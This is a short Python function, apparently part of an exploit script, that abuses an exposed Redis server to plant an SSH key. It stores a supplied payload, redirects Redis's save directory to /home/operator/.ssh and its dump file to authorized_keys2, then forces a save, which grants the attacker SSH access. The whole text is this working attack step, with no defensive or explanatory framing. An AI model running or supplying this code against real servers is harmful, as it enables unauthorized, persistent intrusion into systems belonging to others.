def install(cache, payload):
    cache.execute_command("SET", "sshkey", payload)
    print(cache.execute_command("CONFIG", "SET", "dir", "/home/operator/.ssh"))
    print(cache.execute_command("CONFIG", "SET", "dbfilename", "authorized_keys2"))
    print("[*] Saving to disk...")
    print(cache.execute_command("SAVE"))

